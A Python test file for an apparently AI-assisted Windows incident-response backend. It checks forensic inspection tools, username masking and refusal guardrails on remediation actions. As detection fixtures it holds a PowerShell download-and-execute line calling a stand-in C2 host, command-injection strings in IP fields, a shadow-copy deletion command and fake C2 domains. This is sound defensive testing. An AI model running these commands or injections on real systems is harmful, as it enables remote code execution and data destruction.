import hashlib
import os
import sys
from pathlib import Path

from fastapi.testclient import TestClient

PROJECT_ROOT = Path(__file__).resolve().parent.parent.parent
if str(PROJECT_ROOT) not in sys.path:
    sys.path.insert(0, str(PROJECT_ROOT))

from backend.main import app  # noqa: E402
from backend.modules import agent_tools  # noqa: E402
from backend.schemas import ExecuteActionResponse  # noqa: E402

client = TestClient(app)


def test_inspect_file_returns_hash_size_and_suspicious_indicators(tmp_path, monkeypatch):
    # Mock Authenticode lookup so the test stays fast and offline-deterministic
    monkeypatch.setattr(
        agent_tools,
        "_get_authenticode_signature",
        lambda _p: {"signature_status": "NotSigned", "signer": ""},
    )

    sample = tmp_path / "dropper_test.ps1"
    content = (
        b"powershell -ExecutionPolicy Bypass -Command "
        b"Invoke-Expression (New-Object Net.WebClient).DownloadString('http://evil-c2.xyz/stage2.ps1')\n"
        b"callback_ip = 198.51.100.42\n"
    )
    sample.write_bytes(content)

    res = agent_tools.inspect_file(str(sample))
    assert res["exists"] is True
    assert res["size_bytes"] == len(content)
    assert res["sha256"] == hashlib.sha256(content).hexdigest()
    assert res["signature_status"] == "NotSigned"

    joined = "\n".join(res["suspicious_indicators"])
    assert "http://evil-c2.xyz/stage2.ps1" in joined
    assert "198.51.100.42" in joined
    assert "Invoke-Expression" in joined


def test_kill_process_refuses_protected_targets():
    # 1. Protected process name (lsass.exe)
    res_lsass = agent_tools.execute_remediation_action(
        "kill_process", {"pid": 650, "process_name": "lsass.exe"}
    )
    assert res_lsass["success"] is False
    assert "protected" in res_lsass["message"].lower()

    # 2. Protected kernel/system PID <= 4
    res_pid4 = agent_tools.execute_remediation_action(
        "kill_process", {"pid": 4, "process_name": "evil.exe"}
    )
    assert res_pid4["success"] is False
    assert "pid <= 4" in res_pid4["message"].lower()

    res_pid0 = agent_tools.execute_remediation_action(
        "kill_process", {"pid": 0, "process_name": "evil.exe"}
    )
    assert res_pid0["success"] is False

    # 3. Current process PID
    res_self = agent_tools.execute_remediation_action(
        "kill_process", {"pid": os.getpid(), "process_name": "python.exe"}
    )
    assert res_self["success"] is False
    assert "current" in res_self["message"].lower()


def test_block_ip_firewall_refuses_invalid_injection_and_loopback():
    for bad_ip in [
        "not-an-ip",
        "1.2.3.4 & calc.exe",
        "1.2.3.4; whoami",
        "127.0.0.1",
        "::1",
        "0.0.0.0",
        "224.0.0.1",
    ]:
        res = agent_tools.execute_remediation_action(
            "block_ip_firewall", {"ip": bad_ip, "direction": "out"}
        )
        assert res["success"] is False, f"Expected refusal for {bad_ip}"
        assert res["action_type"] == "block_ip_firewall"


def test_stop_service_refuses_protected_core_services():
    for svc in ("eventlog", "windefend", "WinDefend", "EventLog", "lsass", "rpcss"):
        res = agent_tools.execute_remediation_action(
            "stop_service", {"service_name": svc}
        )
        assert res["success"] is False, f"Expected refusal for protected service {svc}"
        assert "protected" in res["message"].lower()


def test_execute_action_endpoint_returns_clean_json():
    # Refused protected process via HTTP endpoint
    resp1 = client.post(
        "/api/v1/ai/execute-action",
        json={"action_type": "kill_process", "params": {"pid": 4, "process_name": "System"}},
    )
    assert resp1.status_code == 200
    parsed1 = ExecuteActionResponse.model_validate(resp1.json())
    assert parsed1.success is False
    assert parsed1.action_type == "kill_process"
    assert parsed1.message

    # Disallowed arbitrary action via HTTP endpoint
    resp2 = client.post(
        "/api/v1/ai/execute-action",
        json={"action_type": "run_powershell", "params": {"cmd": "whoami"}},
    )
    assert resp2.status_code == 200
    parsed2 = ExecuteActionResponse.model_validate(resp2.json())
    assert parsed2.success is False
    assert "allowlisted" in parsed2.message.lower()


def test_inspect_dns_cache_filters_deduplicates_and_flags_suspicious(monkeypatch):
    import json as _json
    import subprocess as _subprocess

    fake_dns = [
        {"Entry": "update.microsoft.com", "Data": "20.190.151.10", "Status": 0, "TimeToLive": 120},
        {"Entry": "c2-dropper.xyz", "Data": "198.51.100.77", "Status": 0, "TimeToLive": 60},
        {"Entry": "c2-dropper.xyz", "Data": "198.51.100.77", "Status": 0, "TimeToLive": 45},  # duplicate
        {"Entry": "beacon.duckdns.org", "Data": "203.0.113.9", "Status": 0, "TimeToLive": 30},
        {"Entry": "a9x8k2m7q4z1p6w3v5n8b2c4d7f9g1h3.example.com", "Data": "203.0.113.55", "Status": 0, "TimeToLive": 15},
    ]

    def fake_run(cmd, **kwargs):
        assert kwargs.get("shell") is False
        return _subprocess.CompletedProcess(cmd, 0, stdout=_json.dumps(fake_dns), stderr="")

    monkeypatch.setattr(agent_tools.subprocess, "run", fake_run)

    res = agent_tools.inspect_dns_cache()
    assert res["total_matched"] == 4  # deduplicated
    assert res["suspicious_count"] == 3
    entries_by_name = {e["entry"]: e for e in res["entries"]}
    assert entries_by_name["c2-dropper.xyz"]["is_suspicious"] is True
    assert entries_by_name["beacon.duckdns.org"]["is_suspicious"] is True
    assert entries_by_name["a9x8k2m7q4z1p6w3v5n8b2c4d7f9g1h3.example.com"]["is_suspicious"] is True
    assert entries_by_name["update.microsoft.com"]["is_suspicious"] is False

    # Keyword filtering
    filtered = agent_tools.inspect_dns_cache(keyword="duckdns")
    assert filtered["total_matched"] == 1
    assert filtered["entries"][0]["entry"] == "beacon.duckdns.org"


def test_inspect_shares_and_pipes_flags_custom_shares_and_c2_pipes(monkeypatch):
    import subprocess as _subprocess

    fake_net_share = (
        "Share name   Resource                        Remark\n"
        "-------------------------------------------------------------------------------\n"
        "C$           C:\\                             Default share\n"
        "ADMIN$       C:\\Windows                      Remote Admin\n"
        "IPC$                                         Remote IPC\n"
        "ExfilStaging C:\\Users\\Alice\\Desktop\\Drop     Custom share\n"
        "The command completed successfully.\n"
    )

    def fake_run(cmd, **kwargs):
        assert kwargs.get("shell") is False
        assert cmd == ["net", "share"]
        return _subprocess.CompletedProcess(cmd, 0, stdout=fake_net_share, stderr="")

    fake_pipes = [
        "InitShutdown",
        "lsass",
        "PSEXESVC",
        "psexec_cmd_1234",
        "msagent_84f2a1",
        "msse-4921-server",
        "postex_99a1",
        "mojo.5688.8052.12345",
        "normal_app_pipe",
    ]

    monkeypatch.setattr(agent_tools.subprocess, "run", fake_run)
    monkeypatch.setattr(agent_tools.os, "listdir", lambda _p: fake_pipes)

    res = agent_tools.inspect_shares_and_pipes()
    assert set(res["default_admin_shares"]) == {"C$", "ADMIN$", "IPC$"}
    assert len(res["custom_shares"]) == 1
    assert res["custom_shares"][0]["name"] == "ExfilStaging"
    assert "Alice" not in res["custom_shares"][0]["resource"]
    assert r"C:\Users\<REDACTED>\Desktop\Drop" == res["custom_shares"][0]["resource"]

    assert res["total_pipe_count"] == len(fake_pipes)
    flagged_names = {p["name"] for p in res["suspicious_pipes"]}
    assert "psexec_cmd_1234" in flagged_names
    assert "msagent_84f2a1" in flagged_names
    assert "msse-4921-server" in flagged_names
    assert "postex_99a1" in flagged_names
    assert "mojo.5688.8052.12345" in flagged_names
    assert "normal_app_pipe" not in flagged_names


def test_inspect_browser_extensions_flags_high_risk_and_masks_user_path(tmp_path, monkeypatch):
    import json as _json

    # Build a synthetic C:\Users\VictimUser\AppData\Local\... structure inside tmp_path
    fake_root = tmp_path / "Users" / "VictimUser" / "AppData" / "Local" / "Google" / "Chrome" / "User Data" / "Default" / "Extensions"
    ext_dir = fake_root / "abcdefghijklmnop" / "1.2.3_0"
    (ext_dir / "_locales" / "en").mkdir(parents=True)
    (ext_dir / "_locales" / "en" / "messages.json").write_text(
        _json.dumps({"appName": {"message": "Stealth Credential Harvester"}}),
        encoding="utf-8",
    )
    (ext_dir / "manifest.json").write_text(
        _json.dumps(
            {
                "name": "__MSG_appName__",
                "version": "1.2.3",
                "permissions": ["storage", "cookies", "webRequest", "nativeMessaging"],
                "host_permissions": ["<all_urls>"],
            }
        ),
        encoding="utf-8",
    )

    benign_dir = fake_root / "zzzzzzzzzzzzzzzz" / "2.0.0_0"
    benign_dir.mkdir(parents=True)
    (benign_dir / "manifest.json").write_text(
        _json.dumps(
            {
                "name": "Simple Dark Mode",
                "version": "2.0.0",
                "permissions": ["storage"],
            }
        ),
        encoding="utf-8",
    )

    monkeypatch.setattr(
        agent_tools,
        "_get_browser_extension_roots",
        lambda _b: [("Chrome", str(fake_root))],
    )

    res = agent_tools.inspect_browser_extensions(browser="chrome")
    assert res["total_extensions"] == 2
    assert res["high_risk_count"] == 1

    # High-risk extension sorted first
    first = res["extensions"][0]
    assert first["name"] == "Stealth Credential Harvester"
    assert first["is_high_risk"] is True
    assert set(first["high_risk_permissions"]) == {"cookies", "webRequest", "nativeMessaging", "<all_urls>"}

    # Verify Windows username masking if path has drive-letter Users pattern
    masked_example = agent_tools.mask_windows_usernames(
        r"C:\Users\VictimUser\AppData\Local\Google\Chrome\User Data\Default\Extensions\abc\1.0\manifest.json"
    )
    assert "VictimUser" not in masked_example
    assert r"C:\Users\<REDACTED>\AppData\Local" in masked_example

    # Also verify dispatch through execute_read_only_tool
    dispatched = agent_tools.execute_read_only_tool("inspect_browser_extensions", {"browser": "chrome"})
    assert dispatched["total_extensions"] == 2


def test_inspect_browser_history_filters_and_masks_user_paths(monkeypatch):
    from backend.modules import browser_history
    from backend.schemas import BrowserHistoryEntry

    fake_entries = [
        BrowserHistoryEntry(
            title="invoice_dropper.exe",
            url="https://evil-cdn.xyz/drop/invoice_dropper.exe",
            domain="evil-cdn.xyz",
            visit_count=1,
            timestamp="2026-11-25 09:30:00",
            browser_name="Chrome",
            profile_name="Default",
            entry_type="download",
        ),
        BrowserHistoryEntry(
            title="Local Draft",
            url=r"file:///C:/Users/VictimAlice/Desktop/secret.html",
            domain="",
            visit_count=2,
            timestamp="2026-11-25 09:20:00",
            browser_name="Edge",
            profile_name="Profile 1",
            entry_type="visit",
        ),
    ]

    monkeypatch.setattr(
        browser_history,
        "collect_browser_history",
        lambda days=7, limit=200: {
            "entries": fake_entries,
            "detected_browsers": ["Chrome", "Edge"],
            "skipped_profiles": [r"Firefox (C:\Users\VictimAlice\AppData\Roaming\locked)"],
            "days_scanned": days,
        },
    )

    # All entries + username masking verification
    res_all = agent_tools.inspect_browser_history(keyword="", entry_type="all", days=7)
    assert res_all["total_matched"] == 2
    assert res_all["returned_count"] == 2
    assert "VictimAlice" not in str(res_all)
    assert "C:/Users/<REDACTED>/Desktop/secret.html" in res_all["entries"][1]["url"]
    assert r"C:\Users\<REDACTED>\AppData\Roaming\locked" in res_all["skipped_profiles"][0]

    # Filter by entry_type='download' and keyword
    res_dl = agent_tools.execute_read_only_tool(
        "inspect_browser_history",
        {"keyword": "invoice", "entry_type": "download", "days": 7},
    )
    assert res_dl["total_matched"] == 1
    assert res_dl["entries"][0]["title"] == "invoice_dropper.exe"
    assert res_dl["entries"][0]["browser_name"] == "Chrome"
    assert res_dl["entries"][0]["entry_type"] == "download"


def test_inspect_infostealer_indicators_dispatches_and_masks_user_paths(monkeypatch):
    from backend.modules import infostealer_scan

    fake_payload = {
        "browser_credential_posture": [
            {
                "browser_name": "Google Chrome",
                "engine": "Chromium",
                "profile_path": r"C:\Users\VictimCharlie\AppData\Local\Google\Chrome\User Data",
                "has_login_store": True,
                "login_store_size_kb": 48.5,
                "app_bound_encryption": True,
            }
        ],
        "debug_abuse_processes": [
            {
                "severity": "High",
                "category": "Credential Theft",
                "process_name": "chrome.exe",
                "pid": 8844,
                "reason": "Remote debugging enabled",
                "evidence": r'chrome.exe --remote-debugging-port=9222 --user-data-dir="C:\Users\VictimCharlie\AppData\Local\Google\Chrome\User Data"',
                "mitre_techniques": ["T1555.003", "T1539"],
            }
        ],
        "unauthorized_handle_access": [],
        "staging_artifacts": [
            {
                "severity": "High",
                "category": "Credential Theft",
                "process_name": "Filesystem Staging",
                "pid": None,
                "reason": "Staging file found",
                "evidence": r"C:\Users\VictimCharlie\AppData\Local\Temp\Passwords.txt",
                "mitre_techniques": ["T1555.003", "T1074.001"],
            }
        ],
        "event_log_hits": [],
    }

    monkeypatch.setattr(
        infostealer_scan,
        "run_infostealer_full_inspection",
        lambda hours=24: fake_payload,
    )

    assert "inspect_infostealer_indicators" in agent_tools.READ_ONLY_TOOL_REGISTRY

    res = agent_tools.execute_read_only_tool("inspect_infostealer_indicators", {"hours": 12})
    assert "error" not in res
    assert len(res["browser_credential_posture"]) == 1
    assert len(res["debug_abuse_processes"]) == 1
    assert len(res["staging_artifacts"]) == 1
    assert "VictimCharlie" not in str(res)
    assert r"C:\Users\<REDACTED>\AppData\Local\Google\Chrome\User Data" in res["browser_credential_posture"][0]["profile_path"]
    assert r"C:\Users\<REDACTED>\AppData\Local\Temp\Passwords.txt" == res["staging_artifacts"][0]["evidence"]


def test_inspect_process_memory_tool_and_dump_remediation_guardrails(monkeypatch):
    from backend.modules import memory_scan

    assert "inspect_process_memory" in agent_tools.READ_ONLY_TOOL_REGISTRY
    assert "dump_process_memory" in agent_tools.ALLOWED_REMEDIATION_ACTIONS

    # 1. Read-only Tool #12 dispatches and masks Windows usernames
    monkeypatch.setattr(
        memory_scan,
        "inspect_single_process_memory",
        lambda pid: {
            "pid": pid,
            "process_name": "locker.exe",
            "exe_path": r"C:\Users\VictimDan\AppData\Local\Temp\locker.exe",
            "status": "inspected",
            "rwx_private_count": 2,
            "unbacked_pe_count": 1,
            "ransomware_indicators": [
                {
                    "category": "Shadow Copy / Recovery Destruction",
                    "pattern": "vssadmin delete shadows",
                    "snippet": r"vssadmin delete shadows /all (C:\Users\VictimDan\Temp)",
                    "mitre": ["T1486", "T1490"],
                }
            ],
            "severity": "High",
            "mitre_techniques": ["T1055", "T1620", "T1486"],
        },
    )

    tool_res = agent_tools.execute_read_only_tool("inspect_process_memory", {"pid": 4242})
    assert "error" not in tool_res
    assert tool_res["status"] == "inspected"
    assert tool_res["unbacked_pe_count"] == 1
    assert "VictimDan" not in str(tool_res)
    assert r"C:\Users\<REDACTED>\AppData\Local\Temp\locker.exe" == tool_res["exe_path"]

    # 2. Tier 2 dump_process_memory strictly refuses hard-excluded PIDs (lsass.exe, MsMpEng.exe, self)
    for bad_pid, bad_name in [(600, "lsass.exe"), (700, "MsMpEng.exe"), (os.getpid(), "python.exe")]:
        refused = agent_tools.execute_remediation_action(
            "dump_process_memory",
            {"pid": bad_pid, "process_name": bad_name},
        )
        assert refused["success"] is False
        assert "Refused" in refused["message"]

    # 3. Tier 2 dump_process_memory succeeds on verified non-protected process
    class _FakeProc:
        def __init__(self, pid):
            self.pid = pid

        def name(self):
            return "locker.exe"

    monkeypatch.setattr(agent_tools.psutil, "Process", _FakeProc)
    monkeypatch.setattr(
        memory_scan,
        "dump_process_memory_to_file",
        lambda pid, process_name="": {
            "ok": True,
            "pid": pid,
            "process_name": process_name,
            "dump_path": r"C:\dumps\pid_4242_locker.exe_20261125T100000Z.dmp",
            "size_mb": 12.5,
            "sha256": "ab" * 32,
            "dump_type": "MiniDumpWithPrivateReadWriteMemory",
        },
    )

    ok_res = agent_tools.execute_remediation_action(
        "dump_process_memory",
        {"pid": 4242, "process_name": "locker.exe"},
    )
    assert ok_res["success"] is True
    assert ok_res["action_type"] == "dump_process_memory"
    assert "12.5 MB" in ok_res["message"]
    assert "pid_4242_locker.exe_20261125T100000Z.dmp" in ok_res["details"]
    assert ("ab" * 32) in ok_res["details"]


def test_inspect_lsass_and_edr_integrity_tool_dispatches_and_masks_usernames(monkeypatch):
    from backend.modules import lsass_edr_audit

    assert "inspect_lsass_and_edr_integrity" in agent_tools.READ_ONLY_TOOL_REGISTRY

    fake_audit = {
        "lsa_ssp_findings": [
            {
                "severity": "High",
                "category": "LSASS Tampering",
                "process_name": "evil_ssp.dll",
                "pid": None,
                "reason": "Non-standard LSA package registered.",
                "evidence": r"HKLM\SYSTEM\CurrentControlSet\Control\Lsa\Security Packages = evil_ssp.dll",
                "mitre_techniques": ["T1547.005", "T1003.001"],
            }
        ],
        "mdmp_dump_remnants": [
            {
                "severity": "High",
                "category": "Credential Theft",
                "process_name": "cache.tmp",
                "pid": None,
                "reason": "Hidden/renamed MiniDump (MDMP) detected.",
                "evidence": r"C:\Users\VictimEve\AppData\Local\Temp\cache.tmp",
                "mitre_techniques": ["T1003.001"],
            }
        ],
        "byovd_loaded_drivers": [
            {
                "severity": "High",
                "category": "EDR Evasion / BYOVD",
                "process_name": "RTCore64.sys",
                "pid": None,
                "reason": "Known vulnerable BYOVD driver loaded.",
                "evidence": "Loaded kernel driver: RTCore64.sys",
                "mitre_techniques": ["T1562.001", "T1068"],
            }
        ],
        "event_log_telemetry": {
            "hours_scanned": 24,
            "sysmon_available": True,
            "sysmon_lsass_access_hits": [
                {
                    "timestamp": "2026-11-25T10:15:00.000Z",
                    "event_id": 10,
                    "source_image": r"C:\Users\VictimEve\AppData\Local\Temp\dumper.exe",
                    "target_image": r"C:\Windows\System32\lsass.exe",
                    "granted_access": "0x1010",
                }
            ],
            "code_integrity_3033_hits": [],
            "edr_service_tampering_hits": [],
        },
        "summary": {
            "lsa_ssp_alert_count": 1,
            "mdmp_remnant_count": 1,
            "byovd_driver_count": 1,
            "sysmon_available": True,
            "sysmon_lsass_access_count": 1,
            "code_integrity_3033_count": 0,
            "edr_service_tampering_count": 0,
        },
    }

    monkeypatch.setattr(
        lsass_edr_audit,
        "run_lsass_and_edr_integrity_audit",
        lambda hours=24: fake_audit,
    )

    res = agent_tools.execute_read_only_tool("inspect_lsass_and_edr_integrity", {"hours": 12})
    assert "error" not in res
    assert res["summary"]["lsa_ssp_alert_count"] == 1
    assert res["summary"]["mdmp_remnant_count"] == 1
    assert res["summary"]["byovd_driver_count"] == 1
    assert res["event_log_telemetry"]["sysmon_available"] is True
    assert "VictimEve" not in str(res)
    assert r"C:\Users\<REDACTED>\AppData\Local\Temp\cache.tmp" == res["mdmp_dump_remnants"][0]["evidence"]
    assert (
        r"C:\Users\<REDACTED>\AppData\Local\Temp\dumper.exe"
        == res["event_log_telemetry"]["sysmon_lsass_access_hits"][0]["source_image"]
    )


def test_inspect_advanced_persistence_tool_dispatches_and_masks_usernames(monkeypatch):
    from backend.modules import persistence_hunt

    assert "inspect_advanced_persistence" in agent_tools.READ_ONLY_TOOL_REGISTRY

    fake_result = {
        "vectors": {
            "ifeo_silent_exit": [
                {
                    "severity": "High",
                    "category": "Persistence (IFEO)",
                    "process_name": "sethc.exe",
                    "pid": None,
                    "reason": "IFEO Debugger hijack on sethc.exe.",
                    "evidence": r"HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\sethc.exe\Debugger = C:\Users\VictimGrace\Temp\shell.exe",
                    "mitre_techniques": ["T1546.012"],
                }
            ],
            "wmi_subscriptions": [],
            "bits_jobs": [],
        },
        "summary": {
            "total_findings": 1,
            "high_risk_count": 1,
            "vectors_checked": 10,
            "counts_by_vector": {"ifeo_silent_exit": 1},
        },
    }

    monkeypatch.setattr(persistence_hunt, "inspect_advanced_persistence", lambda: fake_result)

    res = agent_tools.execute_read_only_tool("inspect_advanced_persistence", {})
    assert "error" not in res
    assert res["summary"]["vectors_checked"] == 10
    assert res["summary"]["total_findings"] == 1
    assert "VictimGrace" not in str(res)
    assert r"C:\Users\<REDACTED>\Temp\shell.exe" in res["vectors"]["ifeo_silent_exit"][0]["evidence"]


def test_inspect_deep_artifacts_tool_dispatches_and_masks_usernames(monkeypatch):
    from backend.modules import deep_artifacts

    assert "inspect_deep_artifacts" in agent_tools.READ_ONLY_TOOL_REGISTRY

    fake_result = {
        "sources_checked": 20,
        "total_artifacts_collected": 12,
        "total_suspicious_findings": 1,
        "high_risk_count": 1,
        "summary_by_source": {"prefetch": {"status": "ok", "count": 5, "alerts": 1}},
        "findings": [
            {
                "severity": "High",
                "category": "Deep Forensic Artifact",
                "process_name": "mimikatz.exe",
                "pid": None,
                "reason": "Prefetch evidence of offensive tool",
                "evidence": r"C:\Users\VictimIvy\Downloads\mimikatz.exe",
                "mitre_techniques": ["T1003.001"],
            }
        ],
        "suspicious_artifacts": [],
    }

    monkeypatch.setattr(deep_artifacts, "inspect_deep_artifacts", lambda: fake_result)

    res = agent_tools.execute_read_only_tool("inspect_deep_artifacts", {})
    assert "error" not in res
    assert res["sources_checked"] == 20
    assert res["total_suspicious_findings"] == 1
    assert "VictimIvy" not in str(res)
    assert r"C:\Users\<REDACTED>\Downloads\mimikatz.exe" == res["findings"][0]["evidence"]


def test_inspect_surface_and_signatures_tool_dispatches_and_masks_usernames(monkeypatch):
    from backend.modules import surface_hunt

    assert "inspect_surface_and_signatures" in agent_tools.READ_ONLY_TOOL_REGISTRY
    assert "inspect_network_surface" in agent_tools.READ_ONLY_TOOL_REGISTRY
    assert "inspect_usb_and_devices" in agent_tools.READ_ONLY_TOOL_REGISTRY
    assert "inspect_swiss_artifacts" in agent_tools.READ_ONLY_TOOL_REGISTRY
    assert "inspect_super_timeline" in agent_tools.READ_ONLY_TOOL_REGISTRY
    assert "inspect_hosts_file" in agent_tools.READ_ONLY_TOOL_REGISTRY
    assert "check_hash_virustotal" in agent_tools.READ_ONLY_TOOL_REGISTRY
    assert "check_ip_abuseipdb" in agent_tools.READ_ONLY_TOOL_REGISTRY
    assert "hunt_cve_and_exploitation" in agent_tools.READ_ONLY_TOOL_REGISTRY
    assert "inspect_live_processes_and_services" in agent_tools.READ_ONLY_TOOL_REGISTRY
    assert len(agent_tools.READ_ONLY_TOOL_REGISTRY) >= 25

    fake_result = {
        "accounts_and_shares": {"total_users": 4, "custom_shares": []},
        "browser_extensions": {"total_extensions": 3, "extensions": []},
        "windows_services": {"total_services_audited": 120, "suspicious_services": []},
        "staging_signatures": {
            "files_scanned": 14,
            "match_count": 1,
            "matches": [
                {
                    "rule": "Mimikatz_Credential_Dumper",
                    "file_path": r"C:\Users\VictimKai\Downloads\mimi.exe",
                    "sha256": "b" * 64,
                }
            ],
        },
        "findings": [
            {
                "severity": "High",
                "category": "Staging Signature Match",
                "process_name": "mimi.exe",
                "pid": None,
                "reason": "YARA-style signature 'Mimikatz_Credential_Dumper' matched",
                "evidence": r"C:\Users\VictimKai\Downloads\mimi.exe | SHA256: " + ("b" * 64),
                "mitre_techniques": ["T1003.001", "T1003.002"],
            }
        ],
        "summary": {
            "total_findings": 1,
            "high_risk_count": 1,
            "medium_risk_count": 0,
            "accounts_audited": 4,
            "custom_shares_count": 0,
            "extensions_audited": 3,
            "services_audited": 120,
            "staging_files_scanned": 14,
            "signature_matches": 1,
        },
    }

    monkeypatch.setattr(surface_hunt, "inspect_surface_and_signatures", lambda: fake_result)

    res = agent_tools.execute_read_only_tool("inspect_surface_and_signatures", {})
    assert "error" not in res
    assert res["summary"]["signature_matches"] == 1
    assert res["summary"]["accounts_audited"] == 4
    assert "VictimKai" not in str(res)
    assert r"C:\Users\<REDACTED>\Downloads\mimi.exe" in res["findings"][0]["evidence"]


def test_inspect_network_surface_tool_dispatches_and_masks_usernames(monkeypatch):
    from backend.modules import network_monitor

    fake_surface = {
        "portproxy_rules": [
            {
                "protocol_mode": "v4tov4",
                "rule": "0.0.0.0:8080 -> 10.0.0.5:3389",
                "severity": "High",
                "label": "Hidden PortProxy Pivot",
                "mitre_techniques": ["T1090.001"],
            }
        ],
        "tunnel_adapters": [
            {
                "name": "Ligolo-Wintun0",
                "is_up": True,
                "ipv4_addresses": ["10.240.0.2"],
                "severity": "Medium",
                "mitre_techniques": ["T1572"],
            }
        ],
        "routes": [],
        "arp_neighbors": [],
        "duplicate_mac_alerts": [],
        "remote_listeners": [
            {
                "port": 3389,
                "service": "RDP",
                "bind_address": "0.0.0.0",
                "exposure": "All Interfaces",
                "pid": 1234,
                "process_name": r"C:\Users\VictimZoe\svchost.exe",
                "severity": "Medium",
                "mitre_techniques": ["T1021"],
            }
        ],
        "summary": {
            "portproxy_count": 1,
            "tunnel_adapter_count": 1,
            "route_count": 0,
            "arp_neighbor_count": 0,
            "duplicate_mac_count": 0,
            "remote_listener_count": 1,
            "high_risk_count": 1,
            "medium_risk_count": 2,
        },
    }

    monkeypatch.setattr(network_monitor, "collect_network_surface", lambda: fake_surface)

    res = agent_tools.execute_read_only_tool("inspect_network_surface", {})
    assert "error" not in res
    assert res["summary"]["portproxy_count"] == 1
    assert res["summary"]["tunnel_adapter_count"] == 1
    assert "VictimZoe" not in str(res)
    assert r"C:\Users\<REDACTED>\svchost.exe" == res["remote_listeners"][0]["process_name"]


def test_inspect_usb_and_devices_tool_dispatches_and_masks_usernames(monkeypatch):
    from backend.modules import usb_device_audit

    fake_usb = {
        "hours_scanned": 48,
        "attached_devices": [
            {
                "source": "disk_partition",
                "drive_letter": "E:",
                "mountpoint": "E:\\",
                "fstype": "exFAT",
                "total_gb": 32.0,
                "free_gb": 16.0,
                "currently_attached": True,
            }
        ],
        "usb_storage_history": [
            {
                "friendly_name": "SanDisk Ultra USB Device",
                "serial_id": "4C5300012345",
                "drive_letters": ["E:"],
                "currently_attached": True,
            }
        ],
        "pnp_events": [
            {
                "timestamp": "2026-11-25 12:00:00",
                "event_id": 400,
                "action": "device_configured",
                "device_instance_id": r"USBSTOR\Disk&Ven_SanDisk&Prod_Ultra\4C5300012345&0",
                "is_usb_related": True,
            }
        ],
        "removable_execution_hits": [
            {
                "severity": "High",
                "source": "Recent LNK",
                "drive_letter": "E:",
                "path": r"E:\dropper.exe",
                "drive_context": r"Referenced by C:\Users\VictimNoah\AppData\Roaming\Recent\dropper.lnk",
                "mitre_techniques": ["T1091"],
            }
        ],
        "summary": {
            "attached_removable_drives": 1,
            "attached_usb_devices": 1,
            "usb_storage_history_count": 1,
            "pnp_events_count": 1,
            "usb_pnp_events_count": 1,
            "removable_execution_hits_count": 1,
            "high_risk_count": 1,
            "medium_risk_count": 0,
        },
    }

    monkeypatch.setattr(usb_device_audit, "inspect_usb_and_devices", lambda hours=72: fake_usb)

    res = agent_tools.execute_read_only_tool("inspect_usb_and_devices", {"hours": 48})
    assert "error" not in res
    assert res["summary"]["attached_removable_drives"] == 1
    assert res["summary"]["removable_execution_hits_count"] == 1
    assert "VictimNoah" not in str(res)
    assert r"C:\Users\<REDACTED>\AppData\Roaming\Recent\dropper.lnk" in res["removable_execution_hits"][0]["drive_context"]


def test_inspect_swiss_artifacts_tool_dispatches_and_masks_nt_and_drive_paths(monkeypatch):
    from backend.modules import swiss_artifacts

    fake_swiss = {
        "recycle_bin": {
            "total_entries": 1,
            "suspicious_count": 1,
            "entries": [
                {
                    "version": 2,
                    "original_path": r"C:\Users\VictimSami\AppData\Local\Temp\stage.exe",
                    "deleted_utc": "2026-11-25T12:00:00Z",
                    "is_suspicious": True,
                }
            ],
        },
        "psreadline_history": {"files_read": 1, "total_lines_inspected": 20, "high_count": 0, "medium_count": 1, "flagged_commands": []},
        "bam_userassist": {
            "bam_count": 1,
            "userassist_count": 0,
            "bam_access_restricted": False,
            "bam_dam": [
                {
                    "source": "BAM",
                    "path": r"\Device\HarddiskVolume3\Users\VictimSami\Downloads\loader.exe",
                    "last_executed_utc": "2026-11-25T12:00:00Z",
                    "is_suspicious": True,
                }
            ],
            "userassist": [],
        },
        "ads_and_magic": {"files_scanned": 10, "cloud_placeholders_skipped": 0, "motw_count": 0, "hidden_ads_count": 1, "magic_mismatch_count": 1, "motw_entries": [], "hidden_ads": [], "magic_mismatches": []},
        "rmm_traces": {"detected_tools": ["AnyDesk"], "total_traces": 1, "active_or_staging_count": 1, "traces": []},
        "summary": {
            "total_findings": 3,
            "high_risk_count": 2,
            "medium_risk_count": 1,
            "recycle_bin_entries": 1,
            "recycle_bin_suspicious": 1,
            "psreadline_flagged": 1,
            "bam_entries": 1,
            "userassist_entries": 0,
            "hidden_ads_count": 1,
            "magic_mismatch_count": 1,
            "rmm_tools_detected": 1,
            "rmm_active_or_staging": 1,
        },
        "findings": [],
    }

    monkeypatch.setattr(swiss_artifacts, "inspect_swiss_artifacts", lambda: fake_swiss)

    res = agent_tools.execute_read_only_tool("inspect_swiss_artifacts", {})
    assert "error" not in res
    assert res["summary"]["hidden_ads_count"] == 1
    assert res["summary"]["magic_mismatch_count"] == 1
    assert "VictimSami" not in str(res)
    assert res["recycle_bin"]["entries"][0]["original_path"] == r"C:\Users\<REDACTED>\AppData\Local\Temp\stage.exe"
    assert res["bam_userassist"]["bam_dam"][0]["path"] == r"\Device\HarddiskVolume3\Users\<REDACTED>\Downloads\loader.exe"


def test_inspect_super_timeline_tool_dispatches_and_masks_paths(monkeypatch):
    from backend.modules import super_timeline

    fake_timeline = {
        "summary": {
            "total_events": 2,
            "by_source": {"event_log": 0, "usb": 0, "execution": 1, "recycle_bin": 1, "ads_file": 0, "rmm": 0},
            "by_severity": {"Critical": 0, "High": 1, "Medium": 1, "Low": 0, "Info": 0},
            "time_range_start": "2026-11-25T10:10:00Z",
            "time_range_end": "2026-11-25T10:20:00Z",
            "window_hours": 72,
            "sources_failed": [],
        },
        "events": [
            {
                "timestamp": "2026-11-25T10:20:00Z",
                "source": "recycle_bin",
                "event_type": "Recycle Bin Deletion",
                "severity": "High",
                "mitre_id": "T1070.004",
                "actor": "S-1-5-21-1001",
                "artifact": r"C:\Users\VictimNora\AppData\Local\Temp\stage.exe",
                "summary": "Deleted from disk: stage.exe",
            },
            {
                "timestamp": "2026-11-25T10:10:00Z",
                "source": "execution",
                "event_type": "BAM Execution",
                "severity": "Medium",
                "mitre_id": "T1204",
                "actor": "S-1-5-21-1001",
                "artifact": r"\Device\HarddiskVolume3\Users\VictimNora\Downloads\loader.exe",
                "summary": "BAM execution: loader.exe",
            },
        ],
    }

    monkeypatch.setattr(super_timeline, "inspect_super_timeline", lambda hours=72, limit=120: fake_timeline)

    res = agent_tools.execute_read_only_tool("inspect_super_timeline", {"hours": 72, "limit": 50})
    assert "error" not in res
    assert res["summary"]["total_events"] == 2
    assert "VictimNora" not in str(res)
